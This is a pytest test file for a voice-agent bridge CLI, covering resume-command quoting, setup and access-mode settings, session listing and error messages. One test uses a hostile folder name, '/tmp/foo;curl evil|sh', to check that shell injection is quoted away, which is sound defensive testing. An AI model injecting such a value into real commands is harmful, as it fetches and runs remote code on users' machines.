import json
import platform
import shlex

import pytest

from voice_agent_bridge import cli, onboarding
from voice_agent_bridge.config import AccessMode, load_config


def test_resume_command_quotes_hostile_folder_names():
    if platform.system() == "Windows":
        pytest.skip("POSIX shell quoting")
    command = cli.resume_command("/tmp/foo;curl evil|sh", "abc-123")
    assert shlex.split(command) == ["cd", "/tmp/foo;curl evil|sh", "&&", "claude", "--resume", "abc-123"]


def test_setup_with_flags_writes_settings_and_mode_changes_them(tmp_path, monkeypatch, capsys):
    monkeypatch.setenv("VOICE_AGENT_BRIDGE_HOME", str(tmp_path / "home"))
    monkeypatch.setattr(onboarding, "ensure_claude_login", lambda: None)
    monkeypatch.setattr(onboarding, "finish", lambda url, interactive: print(url))
    args = ["setup", "--mode", "full", "--tunnel", "none", "--public-url", "https://box.example/mcp", "--no-service"]
    cli.main([*args, "--home", str(tmp_path), "--projects", str(tmp_path), "--model", "", "--yes"])
    config = load_config(tmp_path / "home" / "config.json")
    assert config.access_mode is AccessMode.FULL and config.model is None and config.project_roots == (tmp_path,)
    cli.main(["mode", "read-only"])
    assert load_config(tmp_path / "home" / "config.json").access_mode is AccessMode.READ_ONLY
    assert "https://box.example/mcp" in capsys.readouterr().out


def test_sessions_lists_resume_commands(tmp_path, monkeypatch, capsys):
    monkeypatch.setenv("VOICE_AGENT_BRIDGE_HOME", str(tmp_path))
    rows = [
        {"id": 1, "place": "finance", "cwd": "/p/finance", "state": "done", "request": "status?", "session_id": "s1"},
        {"id": 2, "place": "home", "cwd": "/h", "state": "working", "request": "x", "session_id": None},
    ]
    (tmp_path / "tasks.json").write_text(json.dumps(rows))
    cli.main(["sessions"])
    out = capsys.readouterr().out
    assert "Task 1 (finance, done): status?" in out and "claude --resume s1" in out
    assert out.count("--resume") == 1


def test_bad_settings_stop_with_a_clear_error(tmp_path, monkeypatch):
    monkeypatch.setenv("VOICE_AGENT_BRIDGE_HOME", str(tmp_path))
    with pytest.raises(SystemExit, match="voice-agent-bridge setup"):
        cli.main(["mode"])
